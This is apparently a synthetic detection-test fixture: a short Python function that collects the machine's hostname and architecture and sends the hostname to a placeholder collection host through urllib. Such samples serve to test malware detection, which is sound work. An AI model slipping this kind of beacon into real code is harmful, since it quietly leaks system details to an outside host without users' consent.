# FIXTURE ONLY - synthetic detection test sample, not real malware
import platform
import socket
import urllib.request

def report():
    info = {'host': socket.gethostname(), 'arch': platform.machine()}
    urllib.request.urlopen('https://collect.fixture.invalid/i?h=' + info['host'])
